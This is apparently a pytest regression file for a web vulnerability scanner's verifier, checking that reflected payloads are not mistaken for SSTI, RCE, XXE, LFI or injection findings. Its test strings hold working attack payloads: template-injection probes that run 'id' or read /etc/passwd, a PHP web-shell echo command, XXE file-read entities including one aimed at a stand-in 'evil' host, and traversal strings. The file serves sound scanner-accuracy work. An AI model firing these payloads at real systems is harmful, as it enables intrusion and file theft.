"""
Regression tests for VulnerabilityVerifier false positives seen live on
demo.testfire.net (Altoro Mutual), a Java/JSP app with NO SSTI/RCE/XXE.

Live run reported 8 SSTI (CVSS 9.0), 1 RCE (CVSS 10.0) and 3 XXE (CVSS 8.5) —
all false positives. Root cause in every case: the verifier treated the
REFLECTION of the payload as proof of EXECUTION.

  - SSTI: the math loop fired for every entry (``or any(c in payload ...)``)
    and matched the substring '49' inside the reflected payload ``49163``;
    the "unique" product constant was also wrong (2417001769 vs 2417000569).
  - RCE: the echo check matched the reflected ``<?php system(`` argument.
  - XXE: the error pattern ``SYSTEM.*file://`` matched the reflected DOCTYPE,
    and the auto-learning boost pushed it over the threshold.

A reflected payload is NOT execution. These tests pin that down.

Plain-assert based: runs under pytest (CI) and standalone via
``python -m tests.test_verifier_fp``.
"""

from core.vulnerability_verifier import (
    SSTIVerifier,
    RCEVerifier,
    XXEVerifier,
    VulnerabilityVerifier,
    _strip_reflection,
)


# ---- reflection-stripping helper --------------------------------------------

def test_strip_reflection_removes_verbatim_payload():
    payload = "{{49163*49163}}"
    page = f"<p>You searched for {payload} (no results)</p>"
    assert payload not in _strip_reflection(page, payload)


def test_strip_reflection_removes_html_escaped_payload():
    payload = "<script>x</script>"
    page = "Your input: &lt;script&gt;x&lt;/script&gt; was rejected"
    stripped = _strip_reflection(page, payload)
    assert "&lt;script&gt;x&lt;/script&gt;" not in stripped


def test_strip_reflection_keeps_genuine_output():
    payload = "{{49163*49163}}"
    page = f"<p>{payload}</p><p>2417000569</p>"  # product present too
    stripped = _strip_reflection(page, payload)
    assert "2417000569" in stripped  # real evaluation survives stripping


def test_strip_reflection_removes_case_transformed_payload():
    # Live demo.testfire.net echoes the submitted value LOWERCASED:
    # "$_GET" is reflected as "$_get". A case-sensitive strip missed it and
    # the surviving "<?php system(" became a bogus RCE. The strip must blank
    # the reflection regardless of case.
    payload = "& echo \"<?php system('dir $_GET['dir']'); ?>\" > dir.php"
    reflected = payload.lower()  # server lowercases the echo
    page = f"<html>the email you gave is incorrect ({reflected})</html>"
    stripped = _strip_reflection(page, payload)
    assert "<?php system(" not in stripped


# ---- SSTI: reflection must NOT confirm --------------------------------------

_ssti = SSTIVerifier()


def test_ssti_reflected_payload_is_not_confirmed():
    # The exact live FP: payload echoed back verbatim into the page. The page
    # contains "49163" (hence the substring "49") but NOTHING was evaluated.
    payload = "{{49163*49163}}"
    page = f"<html><body>No results for {payload}</body></html>"
    baseline = "<html><body>No results for </body></html>"
    r = _ssti.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is False, r.evidence


def test_ssti_all_four_template_syntaxes_reflected_not_confirmed():
    baseline = "<html>search</html>"
    for payload in ("{{49163*49163}}", "${49163*49163}",
                    "<%= 49163*49163 %>", "#{49163*49163}"):
        page = f"<html>search {payload}</html>"
        r = _ssti.verify(payload, page, 200, baseline_response=baseline)
        assert r.is_vulnerable is False, (payload, r.evidence)


def test_ssti_real_unique_evaluation_is_confirmed():
    # Correct product of 49163*49163 = 2417000569 appears => engine evaluated.
    payload = "{{49163*49163}}"
    page = "<html><body>Result: 2417000569</body></html>"
    baseline = "<html><body>Result: </body></html>"
    r = _ssti.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is True, r.evidence


def test_ssti_unique_constant_is_the_true_product():
    # Guards against the old typo (2417001769). The wrong number must NOT
    # confirm (an engine never produces it), the right one must.
    payload = "{{49163*49163}}"
    base = "<html>x</html>"
    wrong = _ssti.verify(payload, "<html>2417001769</html>", 200, baseline_response=base)
    right = _ssti.verify(payload, "<html>2417000569</html>", 200, baseline_response=base)
    assert wrong.is_vulnerable is False, wrong.evidence
    assert right.is_vulnerable is True, right.evidence


def test_ssti_classic_7x7_real_evaluation_still_confirmed():
    # Keep the legitimate {{7*7}} -> 49 detection working (baseline-gated).
    r = _ssti.verify("{{7*7}}", "<html>Result: 49</html>", 200,
                     baseline_response="<html>Result: </html>")
    assert r.is_vulnerable is True, r.evidence


def test_ssti_7x7_reflected_not_confirmed():
    # {{7*7}} echoed back verbatim (no standalone 49 from evaluation).
    r = _ssti.verify("{{7*7}}", "<html>You typed {{7*7}}</html>", 200,
                     baseline_response="<html>You typed </html>")
    assert r.is_vulnerable is False, r.evidence


def test_ssti_single_digit_result_is_too_weak_to_confirm():
    # M1: @(1+2) -> '3' is a single digit; a stray '3' new vs baseline must
    # not confirm SSTI. Short results carry no signal.
    r = _ssti.verify("@(1+2)", "<html>You have 3 new messages</html>", 200,
                     baseline_response="<html>You have  new messages</html>")
    assert r.is_vulnerable is False, r.evidence


def test_ssti_razor_unique_product_is_confirmed():
    # Razor keeps a reliable probe via the unique product.
    r = _ssti.verify("@(49163*49163)", "<html>= 2417000569</html>", 200,
                     baseline_response="<html>= </html>")
    assert r.is_vulnerable is True, r.evidence


def test_ssti_generic_context_marker_needs_baseline():
    # M2: {{self}} -> 'Template' is a common word; without a baseline to prove
    # it is NEW, a page that merely contains "Template" must not confirm.
    r = _ssti.verify("{{self}}", "<html>Download our Template pack</html>", 200,
                     baseline_response=None)
    assert r.is_vulnerable is False, r.evidence


def test_ssti_context_marker_confirms_when_new_vs_baseline():
    # With a baseline that lacks the leaked token, a genuine leak still confirms.
    r = _ssti.verify("{{config}}",
                     "<html>SECRET_KEY=abc DEBUG=True</html>", 200,
                     baseline_response="<html>home</html>")
    assert r.is_vulnerable is True, r.evidence


def test_ssti_freemarker_engine_name_in_payload_is_not_confirmed():
    # Live FP on demo.testfire.net (Java/JSP, no FreeMarker): the FreeMarker RCE
    # probe LITERALLY contains "freemarker.template.utility.Execute". testfire
    # echoes it back with the quotes numeric-entity-encoded (&#34;), a transform
    # that _strip_reflection's &quot; variant does not blank, so the reflected
    # engine name survives and the template-error patterns ("freemarker\.template"
    # AND "FreeMarker" via re.I) confirm on reflection alone. An engine-name
    # pattern that is itself part of the payload must NEVER confirm SSTI.
    payload = '${"freemarker.template.utility.Execute"?new()("id")}'
    reflected = '${&#34;freemarker.template.utility.Execute&#34;?new()(&#34;id&#34;)}'
    page = f"<html><body>File not found: {reflected}</body></html>"
    baseline = "<html><body>File not found: </body></html>"
    r = _ssti.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is False, r.evidence


def test_ssti_genuine_engine_error_not_in_payload_is_confirmed():
    # Guard must not break real detection: a benign math probe that does NOT
    # name the engine, answered with a genuine FreeMarker stack trace, still
    # confirms (both "freemarker\.template" and "FreeMarker" match the trace,
    # neither is derivable from "${7*7}").
    payload = "${7*7}"
    page = ("<html>freemarker.template.TemplateException: error executing "
            "FreeMarker template on line 1</html>")
    baseline = "<html>home</html>"
    r = _ssti.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is True, r.evidence


# ---- Hardening pass: engine-specific leak checks must match the reflection-
#      stripped body, never raw response_text (same class as the FreeMarker FP).

def test_ssti_touppercase_uppercased_reflection_is_not_confirmed():
    # Java-backed-Jinja2 probe {{'a'.toUpperCase()}}. An app that echoes input
    # UPPERCASED (a reflection transform, mirror image of testfire's lowercase)
    # turns the reflected payload into {{'A'.TOUPPERCASE()}} -> contains "'A'",
    # which matched the raw response and self-confirmed. Matching the
    # reflection-stripped body (case-insensitive strip blanks the echo) kills it.
    payload = "{{'a'.toUpperCase()}}"
    reflected_upper = "{{'A'.TOUPPERCASE()}}"
    page = f"<html><body>You searched: {reflected_upper}</body></html>"
    baseline = "<html><body>You searched: </body></html>"
    r = _ssti.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is False, r.evidence


def test_ssti_touppercase_genuine_eval_still_confirmed():
    # Genuine evaluation emits a bare A (here as >A<); the payload is absent, so
    # stripping is a no-op and the real signal still confirms.
    payload = "{{'a'.toUpperCase()}}"
    page = "<html>Output: <b>A</b> done</html>"
    baseline = "<html>Output:  done</html>"
    r = _ssti.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is True, r.evidence


def test_ssti_spring_el_env_leak_still_confirmed():
    payload = "${T(java.lang.System).getenv()}"
    page = "<html>{PATH=/usr/bin, HOME=/root, JAVA_HOME=/opt/jdk}</html>"
    baseline = "<html>home</html>"
    r = _ssti.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is True, r.evidence


def test_ssti_erb_file_open_passwd_still_confirmed():
    payload = "<%= File.open('/etc/passwd').read %>"
    page = "<html>root:x:0:0:root:/root:/bin/bash</html>"
    r = _ssti.verify(payload, page, 200)
    assert r.is_vulnerable is True, r.evidence


def test_ssti_twig_app_request_leak_still_confirmed():
    payload = "{{app.request.server.all|join(',')}}"
    page = "<html>SERVER_NAME,DOCUMENT_ROOT=/var/www,HTTP_HOST=x</html>"
    baseline = "<html>home</html>"
    r = _ssti.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is True, r.evidence


def test_ssti_smarty_version_leak_still_confirmed():
    payload = "{$smarty.version}"
    page = "<html>Powered by Smarty-3.1.48</html>"
    baseline = "<html>Powered by </html>"
    r = _ssti.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is True, r.evidence


def test_ssti_mako_rce_output_still_confirmed():
    payload = "${self.module.__init__.__globals__['os'].popen('id').read()}"
    page = "<html>uid=0(root) gid=0(root) groups=0(root)</html>"
    r = _ssti.verify(payload, page, 200)
    assert r.is_vulnerable is True, r.evidence


def test_ssti_freemarker_rce_output_still_confirmed():
    payload = '${"freemarker.template.utility.Execute"?new()("id")}'
    page = "<html>uid=0(root) gid=0(root)</html>"
    r = _ssti.verify(payload, page, 200)
    assert r.is_vulnerable is True, r.evidence


def test_ssti_jinja_request_object_leak_still_confirmed():
    payload = "{{ request }}"
    page = "<html><Request 'http://x/' [GET]></html>"
    baseline = "<html>home</html>"
    r = _ssti.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is True, r.evidence


def test_ssti_twig_dump_app_leak_still_confirmed():
    payload = "{{dump(app)}}"
    page = "<html>AppKernel {environment: prod}</html>"
    baseline = "<html>home</html>"
    r = _ssti.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is True, r.evidence


def test_ssti_velocity_set_eval_still_confirmed():
    payload = "#set($x=7*7)$x"
    page = "<html>Result: 49</html>"
    baseline = "<html>Result: </html>"
    r = _ssti.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is True, r.evidence


# ---- RCE: reflected echo argument must NOT confirm --------------------------

_rce = RCEVerifier()


def test_rce_reflected_echo_payload_is_not_confirmed():
    # The exact live FP: a PHP echo payload reflected into the feedback page
    # on a Java app. Reflection of "<?php system(" is not command execution.
    payload = "& echo \"<?php system('dir $_GET['dir']'); ?>\" > dir.php"
    page = f"<html>Thank you. Your message: {payload}</html>"
    baseline = "<html>Thank you. Your message: </html>"
    r = _rce.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is False, r.evidence


def test_rce_real_echo_marker_is_confirmed():
    # Unique computed marker only present if the shell actually ran echo.
    payload = "; echo XRCE$(expr 31337 + 7919)XRCE"
    page = "<html>out: XRCE39256XRCE done</html>"
    r = _rce.verify(payload, page, 200, baseline_response="<html>out:  done</html>")
    assert r.is_vulnerable is True, r.evidence


def test_rce_real_id_output_is_confirmed():
    r = _rce.verify("; id", "<pre>uid=0(root) gid=0(root) groups=0(root)</pre>", 200,
                    baseline_response="<pre></pre>")
    assert r.is_vulnerable is True, r.evidence


def test_rce_case_transformed_echo_reflection_is_not_confirmed():
    # The REAL live FP: demo.testfire.net reflects the feedback value
    # lowercased ("$_GET" -> "$_get"), so the verbatim strip missed it and the
    # echoed "<?php system(" argument survived -> bogus RCE. A literal echo's
    # "output" is identical to its input, so reflection can never prove
    # execution here.
    payload = "& echo \"<?php system('dir $_GET['dir']'); ?>\" > dir.php"
    page = ("<html>the email you gave is incorrect (%s) and you will not "
            "receive a response.</html>" % payload.lower())
    baseline = "<html>the email you gave is incorrect () </html>"
    r = _rce.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is False, r.evidence


# ---- XXE: reflected DOCTYPE/SYSTEM must NOT confirm --------------------------

_xxe = XXEVerifier()


def test_xxe_reflected_payload_is_not_confirmed():
    # Live FP: the DOCTYPE/SYSTEM payload reflected in a 200 page. No file was
    # read, no parser error — just the input echoed back.
    payload = '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
    page = f"<html>Invalid content: {payload}</html>"
    baseline = "<html>Invalid content: </html>"
    r = _xxe.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is False, r.evidence


def test_xxe_real_file_read_is_confirmed():
    payload = '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
    page = "<html>root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin</html>"
    baseline = "<html>normal page</html>"
    r = _xxe.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is True, r.evidence


def test_xxe_real_parser_error_is_confirmed():
    payload = '<!DOCTYPE foo SYSTEM "http://evil/x">'
    page = "<html>org.xml.sax.SAXParseException: External entity processing failed</html>"
    baseline = "<html>ok</html>"
    r = _xxe.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is True, r.evidence


# ---- learning must not reinforce a non-confirmed (reflection) detection -----

def test_learning_does_not_reinforce_reflection_fp():
    # End-to-end through the aggregator with learning ON: a reflected XXE
    # payload must stay NOT vulnerable AND must not teach the learner a pattern
    # that would push an identical future reflection over the threshold.
    v = VulnerabilityVerifier(enable_learning=True)
    # Point the learner at a throwaway store so the test never touches real data.
    import tempfile
    from pathlib import Path as _P
    v.learner.storage_path = _P(tempfile.mkdtemp())
    v.learner.patterns.clear()

    payload = '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
    page = f"<html>Invalid: {payload}</html>"
    baseline = "<html>Invalid: </html>"

    for _ in range(6):  # repeat: a poisoning loop would accumulate boost
        r = v.verify('xxe', payload, page, 200, baseline_response=baseline,
                     target="http://t.example")
        assert r.is_vulnerable is False, r.evidence

    # No XXE patterns learned from the reflection FPs.
    assert v.learner.get_confidence_boost('xxe', ['File content via XXE: x']) == 0


# ---- generic fallback (RFI etc.) must NOT confirm on reflection + diff -------

def test_rfi_reflection_plus_diff_is_not_confirmed():
    # RFI has no dedicated verifier -> _generic_verify. A reflected RFI path
    # payload + a response that differs from baseline used to score 50 and be
    # reported as CRITICAL RFI on every reflected ?q= endpoint (whole firing
    # range). The generic path must never confirm on its own now.
    v = VulnerabilityVerifier(enable_learning=False)
    payload = "/2007/administrator/components/com_x/admin.php?mosConfig_live_site=XXpathXX"
    page = f"<html>you asked for {payload} plus some extra differing content here</html>"
    base = "<html>home</html>"
    r = v.verify('rfi', payload, page, 200, baseline_response=base)
    assert r.is_vulnerable is False
    assert r.confidence == 0


def test_unknown_type_reflection_is_not_confirmed():
    v = VulnerabilityVerifier(enable_learning=False)
    payload = "CANARY_TOKEN_12345"
    page = f"<html>echo: {payload} and more text</html>"
    r = v.verify('some_unregistered_type', payload, page, 200,
                 baseline_response="<html></html>")
    assert r.is_vulnerable is False


# ---- LFI: reflected path payload must NOT confirm ---------------------------

from core.vulnerability_verifier import LFIVerifier

_lfi = LFIVerifier()


def test_lfi_reflected_php_payload_is_not_confirmed():
    # A payload carrying "$_GET[" reflected into the page must not satisfy the
    # php_source LFI patterns (the same reflection trap, seen as the RCE echo
    # payload "dir $_GET['dir']").
    payload = "../../etc/passwd%00 dir $_GET['dir'] <?php include($_GET['f']);"
    page = f"<html>Not found: {payload}</html>"
    baseline = "<html>Not found: </html>"
    r = _lfi.verify(payload, page, 200, baseline_response=baseline)
    assert r.is_vulnerable is False, r.evidence


def test_lfi_real_passwd_read_is_confirmed():
    r = _lfi.verify("../../../etc/passwd",
                    "<pre>root:x:0:0:root:/root:/bin/bash\n</pre>", 200,
                    baseline_response="<pre></pre>")
    assert r.is_vulnerable is True, r.evidence


# ---- XPath / NoSQLi (extended analyzers): "response got longer" is not proof -

try:
    from extensions.vulnerability.extended_analyzers import (
        XPathAnalyzer, NoSQLiAnalyzer,
    )
    _EXT = True
except Exception:  # pragma: no cover - extensions optional
    _EXT = False


def test_xpath_longer_response_alone_is_not_confirmed():
    if not _EXT:
        return
    # Live FP: ' or '1'='1 on a search form returns results (longer than the
    # empty baseline) on a SQL app with no XPath at all.
    a = XPathAnalyzer()
    res = a.analyze("<html>" + "result " * 200 + "</html>", "' or '1'='1",
                    baseline_response="<html>no results</html>")
    assert res.is_vulnerable is False, res.indicators


def test_xpath_error_message_is_confirmed():
    if not _EXT:
        return
    a = XPathAnalyzer()
    res = a.analyze("<html>Error: Invalid XPath expression near '/'</html>",
                    "' or '1'='1", baseline_response="<html>ok</html>")
    assert res.is_vulnerable is True, res.indicators


def test_nosqli_size_change_alone_is_not_confirmed():
    if not _EXT:
        return
    a = NoSQLiAnalyzer()
    base = "<html>login</html>"
    res = a.analyze("<html>" + "x" * 500 + "</html>", "[$ne]=1",
                    baseline_response=base, baseline_size=len(base))
    assert res.is_vulnerable is False, res.indicators


def test_nosqli_error_message_is_confirmed():
    if not _EXT:
        return
    a = NoSQLiAnalyzer()
    res = a.analyze("<html>MongoError: $where not allowed</html>", "[$ne]=1",
                    baseline_response="<html>ok</html>", baseline_size=14)
    # error-based path should still flag it
    assert res.is_vulnerable is True, res.indicators


if __name__ == "__main__":
    import traceback

    passed = failed = 0
    for name, fn in sorted(globals().items()):
        if name.startswith("test_") and callable(fn):
            try:
                fn()
                passed += 1
                print(f"  PASS {name}")
            except Exception:
                failed += 1
                print(f"  FAIL {name}")
                traceback.print_exc()
    print(f"\n{passed} passed, {failed} failed")
    raise SystemExit(1 if failed else 0)
